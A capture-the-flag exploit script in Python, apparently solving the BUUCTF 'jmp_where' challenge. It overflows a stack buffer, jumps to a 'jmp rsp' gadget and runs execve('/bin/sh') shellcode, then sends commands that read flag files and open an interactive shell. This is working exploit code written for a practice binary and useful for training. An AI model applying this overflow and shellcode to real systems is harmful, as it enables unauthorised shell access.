#!/usr/bin/env python3
# jmp_where (pwn5) — BUUCTF
#
# 漏洞: main 内 read(0, buf, 0x33) 溢出 16 字节栈缓冲 (buf=rbp-0x10, 共读 51 字节)。
# 保护: NX 关(栈可执行 GNU_STACK=RWE) / no canary / no PIE / partial RELRO。
# 手法: ret 覆盖为 jmp rsp (0x400703, 无 PIE 固定, ff e4 在 R E 段内)。
#        leave;ret 后 rsp = buf+32, jmp rsp 跳到 rsp(=buf+32) 处执行 shellcode。
# 坑:   常规 push 型 shellcode 会因 rsp 太近把栈下压写穿自己的尾部(自覆盖)。
#       改用 push-free shellcode: "/bin/sh\\0" 预放在 buf+16(被 pop 走的 saved rbp 槽),
#       用 lea rdi,[rsp-0x10] 引用; 偏移: ret addr 在 buf+24。
import sys
from pwn import *

context(arch='amd64', os='linux', log_level='info')

HOST = "127.0.0.1"   # TODO: 远程 host
PORT = 9997          # TODO: 远程 port (CTF2/wetolink 走 SSL)

jmp_rsp = 0x400703    # ff e4, 在 R E 段内, no PIE 固定地址

# 13-byte push-free execve("/bin/sh", 0, 0)
shellcode = asm('''
    lea rdi, [rsp-0x10]   # rdi = rsp-0x10 = buf+16 -> "/bin/sh\\0"
    xor esi, esi          # argv = NULL
    xor edx, edx          # envp = NULL (entry 时 rdx=0x33 需清)
    mov al, 0x3b          # rax = 59 (execve), 高位本就为 0
    syscall
''')
assert len(shellcode) == 13

payload  = b'A'*16                 # offset 0-15   buffer
payload += b'/bin/sh\x00'          # offset 16-23  saved-rbp 槽 -> 字符串
payload += p64(jmp_rsp)            # offset 24-31  return address
payload += shellcode               # offset 32-44  rsp 指向此处执行
payload  = payload.ljust(51, b'\x90')   # 补齐 51 字节(read 上限), 保证命令不被首个 read 吞掉


def solve(io):
    io.send(payload)               # 恰好 51 字节 -> read(0,buf,51) 返回 51
    io.sendline(b'cat /flag* /home/*/flag* 2>/dev/null; echo PWNED; id')
    io.interactive()


if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] == "local":
        io = process("./pwn5")
        solve(io)
    else:
        io = remote(HOST, PORT, ssl=True, sni=HOST)
        solve(io)
